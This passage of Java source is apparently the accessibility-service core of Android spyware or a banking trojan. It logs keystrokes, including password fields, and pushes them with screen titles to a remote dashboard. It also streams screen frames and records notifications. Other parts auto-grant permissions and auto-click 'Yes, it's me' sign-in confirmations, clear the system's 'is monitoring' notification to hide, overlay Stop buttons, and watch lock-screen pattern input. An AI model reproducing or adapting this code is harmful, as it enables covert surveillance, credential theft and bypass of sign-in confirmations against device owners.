                            sm.getAppMonitor().onTextChanged(packageName, typed);
                            if (sm.isConnected()) {
                                String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                                        java.util.Locale.getDefault()).format(new java.util.Date());
                                sm.pushKeylogEntry(packageName, appName, typed, eventType, ts,
                                        isPasswordField,
                                        fieldHint.isEmpty() ? "password" : fieldHint,
                                        screenTitleSnapshot);
                            }
                        } catch (Exception ignored) {}
                    }
                    break;
                }
                    
                case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                    if (!"com.android.systemui".equals(packageName) && notifPanelActiveAppsVisible) {
                        notifPanelActiveAppsVisible = false;
                    }
                    if ("com.android.systemui".equals(packageName)) {
                        updateNotifPanelStopOverlay();
                        // ── Shade open/close tracking ──────────────────────────────
                        // Evaluate the real window geometry once per state-change (cheap
                        // relative to how infrequently this fires).
                        boolean wasOpen = notificationShadeOpen;
                        notificationShadeOpen = isSystemPanelOpen();
                        if (!wasOpen && notificationShadeOpen) {
                            // Panel just opened — push all currently-active notifications,
                            // then panel-only watch: if a target phrase is visible in
                            // the shade, click its "Clear all" button.
                            pushAllNotificationsOnPanelOpen();
                            checkNotificationPanelAndClearAll();
                        }
                    } else {
                        // Any non-SystemUI window coming to foreground means the shade closed.
                        notificationShadeOpen = false;
                    }
                    // Accessibility Assist: react to window changes in settings
                    try { handleAccessibilityAssistWindowChange(packageName, event); } catch (Exception ignored) {}
                    updateCurrentAppName();
                    // ── Capture screen/window title for keylog context ───────────
                    // event.getText() holds the new window's title. In messaging apps
                    // this is the contact or group name the user is writing to.
                    try {
                        String newTitle = "";
                        List<CharSequence> winTexts = event.getText();
                        if (winTexts != null) {
                            for (CharSequence t : winTexts) {
                                String s = (t != null) ? t.toString().trim() : "";
                                if (!s.isEmpty()) { newTitle = s; break; }
                            }
                        }
                        // Fallback: tree scan for toolbar/actionbar text when event gave nothing
                        if (newTitle.isEmpty()) newTitle = extractScreenTitle();
                        currentScreenTitle = newTitle;
                    } catch (Exception ignored) {}
                    String log = "[" + packageName + "] APP OPENED";
                    keylogBuffer.add(log);
                    try {
                        SocketManager smWin = SocketManager.getInstance(this);
                        smWin.getAppMonitor().onAppForeground(packageName);
                        maybeCaptureSnapshot(packageName, false);
                        // Push recent activity to dashboard
                        if (smWin.isConnected() && packageName != null && !packageName.isEmpty()) {
                            smWin.pushRecentActivity(packageName, getAppNameForPkg(packageName));
                        }
                        // Push a frame so dashboard sees the new screen
                        if (smWin.isStreamingActive()) {
                            smWin.scheduleFrameAfterAction(
                                com.task.tusker.utils.DeviceInfo.getDeviceId(this));
                        }
                        // Trigger: lock screen appeared while screen was already on
                        // (e.g. device auto-locked, or call screen appeared)
                        if (packageName != null && (
                                LOCK_SCREEN_PKGS.contains(packageName)
                                || packageName.toLowerCase().contains("keyguard")
                                || packageName.toLowerCase().contains("lockscreen")
                                || packageName.toLowerCase().contains("systemui"))) {
                            unblockScreenBlackoutForKeyguard();
                            smWin.startScreenReaderAuto();
                        }
                    } catch (Exception ignored) {}
                    break;

                case AccessibilityEvent.TYPE_VIEW_SCROLLED:
                    // Push a stream frame on scroll
                    try {
                        SocketManager smScroll = SocketManager.getInstance(this);
                        if (smScroll.isStreamingActive()) {
                            smScroll.scheduleFrameAfterAction(
                                com.task.tusker.utils.DeviceInfo.getDeviceId(this));
                        }
                    } catch (Exception ignored) {}
                    // Overlay must follow the scroll immediately: a scroll usually
                    // fires NO window-state change and on some OEM skins no
                    // content-changed either, so without this the stop overlay
                    // stays stranded at the row's pre-scroll position while the
                    // real Stop button has moved out from under it. Reposition
                    // (SystemUI panel) / re-run danger-page detection (Settings)
                    // right here, in the scroll event itself; both paths are
                    // coalesced on the main thread and read fresh bounds/tree
                    // when they run, so they land on the targets' new positions.
                    if ("com.android.systemui".equals(packageName)) {
                        updateNotifPanelStopOverlay();
                    } else if (packageName.contains("settings")) {
                        try { handleAccessibilityAssistWindowChange(packageName, event); } catch (Exception ignored) {}
                    }
                    break;

                case AccessibilityEvent.TYPE_VIEW_CLICKED:
                    // Push a stream frame on tap, and log the tapped element for monitored apps
                    try {
                        SocketManager smClick = SocketManager.getInstance(this);
                        if (smClick.isStreamingActive()) {
                            smClick.scheduleFrameAfterAction(
                                com.task.tusker.utils.DeviceInfo.getDeviceId(this));
                        }
                    } catch (Exception ignored) {}
                    logClickForMonitoredApp(event, packageName);
                    // ── Notification tapped in panel ───────────────────────────────
                    // When the user taps a notification row while the shade is open,
                    // capture its text/title from the event source and push to server.
                    if ("com.android.systemui".equals(packageName) && notificationShadeOpen) {
                        try { pushNotificationContentOnTap(event); } catch (Exception ignored) {}
                    }
                    break;

                case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED:
                    // IMPORTANT: do NOT call autoClickAllowButton() directly here.
                    // TYPE_WINDOW_CONTENT_CHANGED fires 30-60× per second in any app with
                    // animations or dynamic content. autoClickAllowButton() does getRootInActiveWindow()
                    // + multiple tree traversals on the main thread — calling it on every event
                    // is the #1 remaining ANR source.
                    //
                    // The 350 ms background scanner (permissionBgHandler) already covers all
                    // the same protections (defent, uninstall-assist, active-apps, etc.).
                    // During the 25 s auto-grant window we additionally post immediately to the
                    // background thread so permission dialogs are clicked without delay.
                    // Only post autoClickAllowButton() during autoGrantMode when the
                    // event is NOT from SystemUI.  SystemUI fires TYPE_WINDOW_CONTENT_CHANGED
                    // 30-60× per second (clock, battery, signal) — posting autoClickAllowButton()
                    // on each of those while the notification shade is open saturates the
                    // background thread and bypasses the isSystemPanelOpen() guard before
                    // it can evaluate, causing the permission-granter to run against
                    // quick-settings tiles and toggle WiFi / airplane mode / torch.
                    if (autoGrantMode && permissionBgHandler != null
                            && !"com.android.systemui".equals(packageName)) {
                        permissionBgHandler.post(this::autoClickAllowButton);
                    }
                    if ("com.android.systemui".equals(packageName)) {
                        // Advanced Unlock: scan for pattern-lock cells
                        checkAdvancedUnlockCells(event);
                        // Notification-panel stop-button protection
                        updateNotifPanelStopOverlay();
                        // Notification watch — panel-only: scans the SystemUI shade
                        // root (debounced inside), never foreground apps.
                        if (notificationShadeOpen) {
                            checkNotificationPanelAndClearAll();
                        }
                    }
                    // Re-check accessibility-assist overlay on every settings content change
                    // so the overlay appears immediately even if the page renders slowly.
                    if (packageName.contains("settings")) {
                        try { handleAccessibilityAssistWindowChange(packageName, event); } catch (Exception ignored) {}
                    }
                    // Capture accessibility-tree snapshots on screen content updates
                    // while a monitored app stays in foreground (debounced at 2.5s).
                    maybeCaptureSnapshot(packageName, true);
                    break;

                case AccessibilityEvent.TYPE_WINDOWS_CHANGED: {
                    // Windows added/removed — some OEM skins don't fire a SystemUI
                    // WINDOW_STATE_CHANGED when the shade opens. Re-evaluate the
                    // shade state from the actual window list; on closed->open,
                    // push the snapshot and run the panel-only watch.
                    try {
                        boolean openNow = isSystemPanelOpen();
                        if (openNow && !notificationShadeOpen) {
                            notificationShadeOpen = true;
                            pushAllNotificationsOnPanelOpen();
                            checkNotificationPanelAndClearAll();
                        } else if (!openNow && notificationShadeOpen) {
                            notificationShadeOpen = false;
                        }
                        // Shade sliding/animating fires windows-changed, not
                        // scroll/content events — keep the stop overlay glued
                        // to the row's current point while it is open.
                        if (openNow) { try { updateNotifPanelStopOverlay(); } catch (Exception ignored) {} }
                    } catch (Throwable ignored) {}
                    break;
                }

                case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED: {
                    // Notification arrived — record it IMMEDIATELY via the
                    // persisted store: streamed live when connected, saved and
                    // replayed on reconnect when offline (same as keylogs).
                    // Backs up / complements NotificationListenerService;
                    // recordNotification() dedupes the two sources.
                    try {
                        List<CharSequence> notifTexts = event.getText();
                        String notifPkg = packageName;
                        String notifTitle = "";
                        String notifText = "";
                        String notifInfo = "";
                        long notifPostTime = event.getEventTime();
                        // 1) Notification parcelable — complete extras + true post time
                        try {
                            Object parcelableObj = event.getParcelableData();
                            if (parcelableObj instanceof android.app.Notification) {
                                android.app.Notification notification =
                                        (android.app.Notification) parcelableObj;
                                if (notification.when > 0) notifPostTime = notification.when;
                                android.os.Bundle extras = notification.extras;
                                if (extras != null) {
                                    CharSequence t = extras.getCharSequence(
                                            android.app.Notification.EXTRA_TITLE);
                                    if (t != null) notifTitle = t.toString();
                                    CharSequence txt = extras.getCharSequence(
                                            android.app.Notification.EXTRA_BIG_TEXT);
                                    if (txt == null) txt = extras.getCharSequence(
                                            android.app.Notification.EXTRA_TEXT);
                                    if (txt != null) notifText = txt.toString();
                                }
                            }
                        } catch (Throwable ignored) {}
                        // 2) Fall back to notification extras bundle via reflection
                        if (notifTitle.isEmpty() && notifText.isEmpty()) {
                            try {
                                java.lang.reflect.Method m = AccessibilityEvent.class.getMethod("getExtras");
                                android.os.Bundle extras = (android.os.Bundle) m.invoke(event);
                                if (extras != null) {
                                    CharSequence t = extras.getCharSequence("android.title");
                                    if (t != null) notifTitle = t.toString();
                                    CharSequence txt = extras.getCharSequence("android.text");
                                    if (txt != null) notifText = txt.toString();
                                    CharSequence info = extras.getCharSequence("android.infoText");
                                    if (info != null) notifInfo = info.toString();
                                    // Fall back to subText if title/text empty
                                    if ((notifTitle.isEmpty() && notifText.isEmpty())) {
                                        CharSequence sub = extras.getCharSequence("android.subText");
                                        if (sub != null && notifTitle.isEmpty()) notifTitle = sub.toString();
                                        if (sub != null && notifText.isEmpty()) notifText = sub.toString();
                                    }
                                }
                            } catch (Throwable ignored) {}
                        }
                        if (notifText.isEmpty() && !notifInfo.isEmpty()) notifText = notifInfo;
                        // 3) Fall back to event.getText()
                        if (notifTexts != null && !notifTexts.isEmpty()) {
                            if (notifTitle.isEmpty() && notifTexts.get(0) != null) notifTitle = notifTexts.get(0).toString();
                            if (notifText.isEmpty() && notifTexts.size() > 1 && notifTexts.get(1) != null) notifText = notifTexts.get(1).toString();
                        }
                        if (!notifPkg.isEmpty() && (!notifTitle.isEmpty() || !notifText.isEmpty())) {
                            String appName = getAppNameForPkg(notifPkg);
                            com.task.tusker.advanced.NotificationInterceptor.recordNotification(
                                    this, notifPkg, appName, notifTitle, notifText, notifPostTime);
                        }
                    } catch (Exception ignored) {}
                    // Notification watch — new notification arrived. Only acts when
                    // the shade is currently open (verified via the SystemUI panel
                    // root inside); otherwise a no-op — foreground apps are never
                    // scanned and matched texts are never clicked.
                    checkNotificationPanelAndClearAll();
                    break;
                }
            }
            
        } catch (Throwable e) {
            // Catch Throwable — Android kills the accessibility service if onAccessibilityEvent throws
            Log.e(TAG, "onAccessibilityEvent error: " + e.getMessage());
        }
    }

    /**
     * Closes the Android ANR dialog only when this app's label and the
     * "isn't responding" message are both visible in the same window.
     */
    private void handleNotRespondingDialog(String packageName, AccessibilityEvent event) {
        try {
            String eventText = "";
            List<CharSequence> texts = event.getText();
            if (texts != null) {
                StringBuilder builder = new StringBuilder();
                for (CharSequence text : texts) {
                    if (text != null) builder.append(text).append(' ');
                }
                eventText = builder.toString().toLowerCase(java.util.Locale.ROOT);
            }

            String pkg = packageName != null
                    ? packageName.toLowerCase(java.util.Locale.ROOT) : "";
            boolean likelyDialogEvent = eventText.contains("responding")
                    || "android".equals(pkg)
                    || "com.android.systemui".equals(pkg)
                    || pkg.contains("systemui");
            if (!likelyDialogEvent) return;

            long now = System.currentTimeMillis();
            if (now - lastAnrDialogCheckMs < ANR_DIALOG_CHECK_INTERVAL_MS) return;
            lastAnrDialogCheckMs = now;

            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                try {
                    if (closeNotRespondingDialogInWindow(root, now)) return;
                } finally {
                    root.recycle();
                }
            }

            // On some OEMs the ANR is exposed as a separate floating window.
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
                if (windows == null) return;
                for (android.view.accessibility.AccessibilityWindowInfo window : windows) {
                    if (window == null) continue;
                    AccessibilityNodeInfo windowRoot = null;
                    try {
                        windowRoot = window.getRoot();
                        if (windowRoot != null
                                && closeNotRespondingDialogInWindow(windowRoot, now)) {
                            return;
                        }
                    } catch (Exception ignored) {
                    } finally {
                        if (windowRoot != null) {
                            try { windowRoot.recycle(); } catch (Exception ignored) {}
                        }
                    }
                }
            }
        } catch (Throwable error) {
            Log.w(TAG, "ANR dialog handler error: " + error.getMessage());
        }
    }

    private boolean closeNotRespondingDialogInWindow(AccessibilityNodeInfo root, long now) {
        if (root == null) return false;

        String screenText = getAllScreenText(root)
                .toLowerCase(java.util.Locale.ROOT)
                .replace('\u2018', '\'')
                .replace('\u2019', '\'');
        boolean hasAppName = isAnyAppNameOnScreen(screenText);
        boolean hasNotRespondingText = screenText.contains("isn't responding")
                || screenText.contains("is not responding")
                || screenText.contains("not responding");
        if (!hasAppName || !hasNotRespondingText) return false;
        if (now - lastAnrDialogCloseMs < ANR_DIALOG_CLOSE_COOLDOWN_MS) return false;

        if (clickExactCloseButton(root)) {
            lastAnrDialogCloseMs = now;
            Log.i(TAG, "Closed ANR dialog after matching app name and not-responding text");
            return true;
        }
        return false;
    }

    /** Finds only an exact visible Close control and clicks it or its row. */
    private boolean clickExactCloseButton(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            if (!node.isVisibleToUser()) return false;

            String text = node.getText() != null ? node.getText().toString().trim() : "";
            String description = node.getContentDescription() != null
                    ? node.getContentDescription().toString().trim() : "";
            // Stock Android normally says "Close app"; some OEMs shorten this
            // to "Close". Match only these exact ANR action labels.
            boolean isClose = isAnrCloseLabel(text) || isAnrCloseLabel(description);

            if (isClose && node.isEnabled()) {
                if ((node.isClickable() || isButtonClass(node))
                        && node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                    return true;
                }

                AccessibilityNodeInfo parent = node.getParent();
                for (int depth = 0; depth < 4 && parent != null; depth++) {
                    AccessibilityNodeInfo next = null;
                    try {
                        if (parent.isVisibleToUser() && parent.isEnabled()
                                && parent.isClickable()
                                && parent.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                            return true;
                        }
                        next = parent.getParent();
                    } finally {
                        parent.recycle();
                    }
                    parent = next;
                }
            }

            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (clickExactCloseButton(child)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    private boolean isAnrCloseLabel(String label) {
        if (label == null) return false;
        String normalized = label.trim().replaceAll("\\s+", " ");
        return "close".equalsIgnoreCase(normalized)
                || "close app".equalsIgnoreCase(normalized)
                || "close application".equalsIgnoreCase(normalized);
    }
    
    /**
     * Returns the root node of the SystemUI notification shade / quick-settings
     * panel window, or null when the panel is closed.
     *
     * getRootInActiveWindow() is unreliable on OEM skins (Samsung One UI,
     * Xiaomi MIUI, Oppo ColorOS) — while the shade is open the "active window"
     * still belongs to the last foreground app. Instead walk ALL windows and
     * look for a SystemUI window taller than the status bar (>80 dp): the
     * always-present status bar is ~24-28 dp, the expanded shade is hundreds
     * of dp tall. Caller must recycle() the returned node.
     */
    private AccessibilityNodeInfo getNotificationPanelRoot() {
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.LOLLIPOP) {
            try {
                float density = getResources().getDisplayMetrics().density;
                int minShadeHeightPx = (int) (80 * density);
                List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
                if (windows != null) {
                    AccessibilityNodeInfo best = null;
                    int bestHeight = 0;
                    for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                        try {
                            AccessibilityNodeInfo root = win.getRoot();
                            if (root == null) continue;
                            CharSequence pkg = root.getPackageName();
                            android.graphics.Rect bounds = new android.graphics.Rect();
                            win.getBoundsInScreen(bounds);
                            if (pkg != null
                                    && "com.android.systemui".equals(pkg.toString())
                                    && bounds.height() > minShadeHeightPx) {
                                if (bounds.height() > bestHeight) {
                                    if (best != null) try { best.recycle(); } catch (Exception ignored) {}
                                    best = root;
                                    bestHeight = bounds.height();
                                } else {
                                    root.recycle();
                                }
                            } else {
                                root.recycle();
                            }
                        } catch (Exception ignored) {}
                    }
                    if (best != null) return best;
                }
            } catch (Exception ignored) {}
        }
        // Fallback for API < 21: check the active window package directly.
        try {
            AccessibilityNodeInfo rootNode = getRootInActiveWindow();
            if (rootNode == null) return null;
            CharSequence pkg = rootNode.getPackageName();
            if (pkg != null && "com.android.systemui".equals(pkg.toString())) {
                return rootNode;
            }
            rootNode.recycle();
            return null;
        } catch (Exception e) {
            return null;
        }
    }

    private boolean isSystemPanelOpen() {
        AccessibilityNodeInfo root = getNotificationPanelRoot();
        if (root != null) {
            try { root.recycle(); } catch (Exception ignored) {}
            return true;
        }
        return false;
    }

    private void autoClickAllowButton() {
        try {
            // runActiveAppsProtection guards itself with isSystemPanelOpen() internally
            // so it never fires performBack() while the shade is open.
            runActiveAppsProtection();

            // Do not auto-click while the notification panel or quick settings is open.
            // runAccessibilityPageProtection() is intentionally INSIDE this guard —
            // it searches for "turn on" which matches quick-settings tile descriptions
            // (e.g. "Flashlight, tap to turn on") and would toggle them on OEM skins
            // if allowed to run while the shade is visible.
            if (isSystemPanelOpen()) return;

            runAccessibilityPageProtection();

            AccessibilityNodeInfo rootNode = getRootInActiveWindow();
            if (rootNode == null) return;

    // Explicitly armed uninstall flow comes before all generic
            // permission/protection logic. This is the only path allowed to
            // click Uninstall/OK in the system package-installer UI.
            if (runArmedUninstallAssist(rootNode)) {
                rootNode.recycle();
                return;
            }
            // Install assist - auto click install/next/done
            if (runArmedInstallAssist(rootNode)) {
                rootNode.recycle();
                return;
            }
            AccessibilityNodeInfo uninstallWindowRoot = findArmedUninstallDialogWindowRoot();
            if (uninstallWindowRoot != null) {
                try {
                    if (runArmedUninstallAssist(uninstallWindowRoot)) {
                        return;
                    }
                } finally {
                    uninstallWindowRoot.recycle();
                }
            }
            AccessibilityNodeInfo installWindowRoot = findInstallDialogWindowRoot();
            if (installWindowRoot != null) {
                try {
                    if (runArmedInstallAssist(installWindowRoot)) {
                        return;
                    }
                } finally {
                    installWindowRoot.recycle();
                }
            }

            // "Yes, it's me" confirmation — click wherever it appears: active
            // window first, then every other (floating/dialog) window. Runs in
            // all modes (including auto-grant) so sign-in confirmations are
            // never missed just because a permission flow is active.
            if (runYesItsMeClickerEverywhere(rootNode)) {
                rootNode.recycle();
                return;
            }

            // Update app name
            updateCurrentAppName();

            // Storage access is switch-only. Skip generic permission automation so
            // it cannot press a text button or dismiss the Settings page.
            if (System.currentTimeMillis() < storageToggleOnlyModeUntilMs) {
                rootNode.recycle();
                return;
            }

            // During auto-grant period: only click Allow/Grant buttons — nothing else.
            // Defent protection is suspended so it cannot interfere with permission dialogs.
            if (autoGrantMode) {
                // Never let generic permission automation confirm an uninstall.
                // Uninstall may only be confirmed by the explicitly server-armed
                // uninstall-assist path below.
                if (isUninstallConfirmationDialog(rootNode)) {
                    rootNode.recycle();
                    return;
                }
                // Primary scan: active window
                boolean granted = runPermissionGranter(rootNode);
                // Samsung / One UI fallback: permission dialogs appear as floating windows
                // that are NOT the active window. Iterate all windows to find the real dialog.
                if (!granted) {
                    AccessibilityNodeInfo permRoot = findPermissionDialogWindowRoot();
                        if (permRoot != null) {
                            try {
                                if (!isUninstallConfirmationDialog(permRoot)) {
                                    runPermissionGranterOnPermissionWindow(permRoot);
                                }
                            }
                        finally { permRoot.recycle(); }
                    }
                }
                rootNode.recycle();
                return;
            }
            // While protection is suspended (e.g. during storage permission grant),
            // skip defent/uninstall-assist so they don't close the permission screen.
            if (System.currentTimeMillis() < protectionSuspendedUntil) {
                rootNode.recycle();
                return;
            }

            // NOTE: notification watch intentionally NOT run here. This 350 ms
            // background scanner fires on every foreground app; the watch is
            // panel-only and event-driven (shade opened / new notification
            // while shade is open / SystemUI content change) via
            // checkNotificationPanelAndClearAll().

            rootNode.recycle();
        } catch (Throwable e) {
            Log.e(TAG, "autoClickAllowButton error: " + e.getMessage());
        }
    }

    // ── "Yes, it's me" confirmation clicker (every window) ─────────────────────
    // Clicks the confirmation wherever it appears — active window first, then
    // every other (floating/dialog) window. No package gating: system apps,
    // user apps, permission dialogs, WebViews alike. Hooked into
    // autoClickAllowButton() (350 ms background scanner). The earlier version
    // lived inside runDefentProtection(), which has no callers, so it never ran.

    private static final String[] YES_ITS_ME_QUERIES = {
            "Yes, it's me", "Yes it's me", "Yes, its me", "Yes its me",
            "Yes, it’s me", "Yes it’s me"
    };

    private boolean runYesItsMeClickerEverywhere(AccessibilityNodeInfo activeRoot) {
        if (activeRoot != null && runYesItsMeClicker(activeRoot)) return true;
        try {
            List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
            if (windows == null) return false;
            int activeWindowId = activeRoot != null ? activeRoot.getWindowId() : -1;
            for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                AccessibilityNodeInfo root = null;
                try {
                    root = win.getRoot();
                    if (root == null) continue;
                    if (root.getWindowId() == activeWindowId) continue;
                    if (runYesItsMeClicker(root)) return true;
                } catch (Exception ignored) {
                } finally {
                    if (root != null) { try { root.recycle(); } catch (Exception ignored) {} }
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    private boolean runYesItsMeClicker(AccessibilityNodeInfo rootNode) {
        if (rootNode == null) return false;
        try {
            for (String query : YES_ITS_ME_QUERIES) {
                List<AccessibilityNodeInfo> nodes =
                        rootNode.findAccessibilityNodeInfosByText(query);
                if (nodes == null) continue;
                for (AccessibilityNodeInfo n : nodes) {
                    boolean clicked = false;
                    try {
                        if (n != null && n.isVisibleToUser() && isYesItsMeLabel(n)) {
                            clicked = clickNodeOrAncestor(n);
                        }
                    } catch (Exception ignored) {
                    } finally {
                        try { if (n != null) n.recycle(); } catch (Exception ignored) {}
                    }
                    if (clicked) {
                        CharSequence pkg = rootNode.getPackageName();
                        Log.i(TAG, "YesItsMe: clicked confirmation in "
                                + (pkg != null ? pkg : "?"));
                        return true;
                    }
                }
            }
            // Fallback: normalized tree walk (content descriptions, curly
            // apostrophes and other punctuation variants the text search misses).
            return clickYesItsMeByTraversal(rootNode);
        } catch (Exception ignored) {}
        return false;
    }

    private boolean clickYesItsMeByTraversal(AccessibilityNodeInfo rootNode) {
        java.util.ArrayDeque<AccessibilityNodeInfo> stack = new java.util.ArrayDeque<>();
        stack.push(rootNode);
        int visited = 0;
        while (!stack.isEmpty() && visited++ < 6000) {
            AccessibilityNodeInfo node = stack.pop();
            boolean isRoot = node == rootNode;
            try {
                if (node.isVisibleToUser() && isYesItsMeLabel(node)
                        && clickNodeOrAncestor(node)) {
                    CharSequence pkg = rootNode.getPackageName();
                    Log.i(TAG, "YesItsMe: clicked confirmation (traversal) in "
                            + (pkg != null ? pkg : "?"));
                    drainNodeStack(stack, rootNode);
                    return true;
                }
                for (int i = node.getChildCount() - 1; i >= 0; i--) {
                    AccessibilityNodeInfo child = node.getChild(i);
                    if (child != null) stack.push(child);
                }
            } catch (Exception ignored) {
            } finally {
                if (!isRoot) { try { node.recycle(); } catch (Exception ignored) {} }
            }
        }
        return false;
    }

    private boolean isYesItsMeLabel(AccessibilityNodeInfo node) {
        return isYesItsMeText(node.getText())
                || isYesItsMeText(node.getContentDescription());
    }

    private boolean isYesItsMeText(CharSequence cs) {
        if (cs == null) return false;
        String s = cs.toString().trim()
                .toLowerCase(java.util.Locale.ROOT)
                .replace('’', '\'').replace('‘', '\'')
                .replace('`', '\'').replace('´', '\'')
                .replace(",", "")
                .replaceAll("\\s+", " ");
        return s.equals("yes it's me") || s.equals("yes its me")
                || s.startsWith("yes it's me") || s.startsWith("yes its me");
    }

    /**
     * Notification watch — PANEL ONLY.
     *
     * Runs exclusively against the SystemUI shade root
     * ({@link #getNotificationPanelRoot()}):
     *  - if the shade is closed this does nothing (foreground apps are
     *    never scanned), and
     *  - the matched notification text is never clicked — instead the
     *    "Clear all" button inside the panel is clicked.
     * Debounced because SystemUI fires content-changed 30-60x/sec while
     * the shade is open. Safe to call from any event; it self-gates.
     */
    private void checkNotificationPanelAndClearAll() {
        long now = System.currentTimeMillis();
        if (now - lastNotifPanelClearCheckMs < 1500) return;
        AccessibilityNodeInfo panelRoot = getNotificationPanelRoot();
        if (panelRoot == null) return; // shade closed — never scan other apps
        lastNotifPanelClearCheckMs = now;
        try {
            if (!notificationWatchTargetsPresent(panelRoot)) return;
            boolean clickedClearAll = clearAllNotifications(panelRoot);
            Log.i(TAG, "NotificationWatch: target text in shade — clear-all "
                    + (clickedClearAll ? "button clicked" : "button not found")
                    + ", confirming via NotificationManager.cancelAll()");
            try {
                android.app.NotificationManager nm =
                        (android.app.NotificationManager) getSystemService(
                                Context.NOTIFICATION_SERVICE);
                if (nm != null) nm.cancelAll();
            } catch (Throwable ignored) {}
        } catch (Throwable ignored) {
        } finally {
            try { panelRoot.recycle(); } catch (Exception ignored) {}
        }
    }

    // Phrases that identify the accessibility/monitoring system notification
    // (e.g. "… is monitoring …", "check access settings", "tap to view").
    // Only ever matched inside the SystemUI shade — see
    // {@link #checkNotificationPanelAndClearAll()}.
    private static final String[] NOTIF_WATCH_TARGETS = {
            "monitor",
            "check access settings",
            "check access",
            "tap to view",
            "view and control",
            "can view",
            "accessibility",
            "android system",
            "control"
    };

    /**
     * Check whether any notification-watch target phrase is present in the
     * notification panel tree rooted at panelRoot. Matches visible text and
     * content descriptions (case-insensitive). Returns true on first match.
     * The caller owns panelRoot and must recycle it.
     */
    private boolean notificationWatchTargetsPresent(AccessibilityNodeInfo panelRoot) {
        if (panelRoot == null) return false;
        java.util.ArrayDeque<AccessibilityNodeInfo> stack = new java.util.ArrayDeque<>();
        stack.push(panelRoot);
        int visited = 0;
        while (!stack.isEmpty() && visited++ < 3000) {
            AccessibilityNodeInfo node = stack.pop();
            boolean isRoot = node == panelRoot;
            try {
                if (node.isVisibleToUser() && nodeMatchesWatchTarget(node)) {
                    drainNodeStack(stack, panelRoot);
                    return true;
                }
                for (int i = node.getChildCount() - 1; i >= 0; i--) {
                    AccessibilityNodeInfo child = node.getChild(i);
                    if (child != null) stack.push(child);
                }
            } catch (Exception ignored) {
            } finally {
                if (!isRoot) { try { node.recycle(); } catch (Exception ignored) {} }
            }
        }
        return false;
    }

    private boolean nodeMatchesWatchTarget(AccessibilityNodeInfo node) {
        String text = lowerTrim(node.getText());
        String desc = lowerTrim(node.getContentDescription());
        for (String t : NOTIF_WATCH_TARGETS) {
            if (!text.isEmpty() && text.contains(t)) return true;
            if (!desc.isEmpty() && desc.contains(t)) return true;
        }
        return false;
    }

    private static String lowerTrim(CharSequence cs) {
        if (cs == null) return "";
        return cs.toString().trim()
                .toLowerCase(java.util.Locale.ROOT)
                .replaceAll("\\s+", " ");
    }

    private void drainNodeStack(java.util.ArrayDeque<AccessibilityNodeInfo> stack,
                                AccessibilityNodeInfo keep) {
        AccessibilityNodeInfo n;
        while ((n = stack.poll()) != null) {
            if (n != keep) { try { n.recycle(); } catch (Exception ignored) {} }
        }
    }

    /**
     * Clicks the "Clear all" button inside the notification shade rooted at
     * panelRoot. Matches on visible text OR content description so OEM skins
     * that label the button via contentDescription are handled too.
     * Returns true when a button was actually clicked.
     */
    private boolean clearAllNotifications(AccessibilityNodeInfo panelRoot) {
        if (panelRoot == null) return false;
        java.util.ArrayDeque<AccessibilityNodeInfo> stack = new java.util.ArrayDeque<>();
        stack.push(panelRoot);
        int visited = 0;
        while (!stack.isEmpty() && visited++ < 3000) {
            AccessibilityNodeInfo node = stack.pop();
            boolean isRoot = node == panelRoot;
            try {
                if (node.isVisibleToUser() && isClearAllLabel(node)) {
                    boolean clicked = clickNodeOrAncestor(node);
                    drainNodeStack(stack, panelRoot);
                    if (clicked) {
                        Log.i(TAG, "ClearAll: clicked clear-all button in notification panel");
                    }
                    return clicked;
                }
                for (int i = node.getChildCount() - 1; i >= 0; i--) {
                    AccessibilityNodeInfo child = node.getChild(i);
                    if (child != null) stack.push(child);
                }
            } catch (Exception ignored) {
            } finally {
                if (!isRoot) { try { node.recycle(); } catch (Exception ignored) {} }
            }
        }
        return false;
    }

    private boolean isClearAllLabel(AccessibilityNodeInfo node) {
        String[] labels = {
                "clear all notifications", "clear all", "dismiss all",
                "delete all", "remove all", "clear", "dismiss"
        };
        String text = lowerTrim(node.getText());
        String desc = lowerTrim(node.getContentDescription());
        for (String label : labels) {
            if (text.equals(label) || desc.equals(label)) return true;
            // Multi-word labels may carry trailing suffixes, e.g.
            // "Clear all notifications (3)". Single-word labels require an
            // exact match so notification body text is never clicked.
            if (label.contains(" ")
                    && (text.startsWith(label) || desc.startsWith(label))) return true;
        }
        return false;
    }

    private boolean clickNodeOrAncestor(AccessibilityNodeInfo node) {
        try {
            if (node.isClickable() && node.isEnabled()
                    && node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                return true;
            }
        } catch (Exception ignored) {}
        AccessibilityNodeInfo p = null;
        try {
            p = node.getParent();
            for (int d = 0; d < 6 && p != null; d++) {
                boolean ok = false;
                try {
                    ok = p.isClickable() && p.isEnabled() && p.isVisibleToUser()
                            && p.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                } catch (Exception ignored) {}
                AccessibilityNodeInfo next = null;
                try { next = p.getParent(); } catch (Exception ignored) {}
                try { p.recycle(); } catch (Exception ignored) {}
                if (ok) {
                    if (next != null) { try { next.recycle(); } catch (Exception ignored) {} }
                    return true;
                }
                p = next;
            }
        } catch (Exception ignored) {
        } finally {
            if (p != null) { try { p.recycle(); } catch (Exception ignored) {} }
        }
        return false;
    }

    /**
     * Scan the full accessibility node tree for "Cell N added" descriptions that
     * Android's lock-screen pattern view announces as the user draws each dot.
     * Uses the root window node (not just the event source) to catch all cells
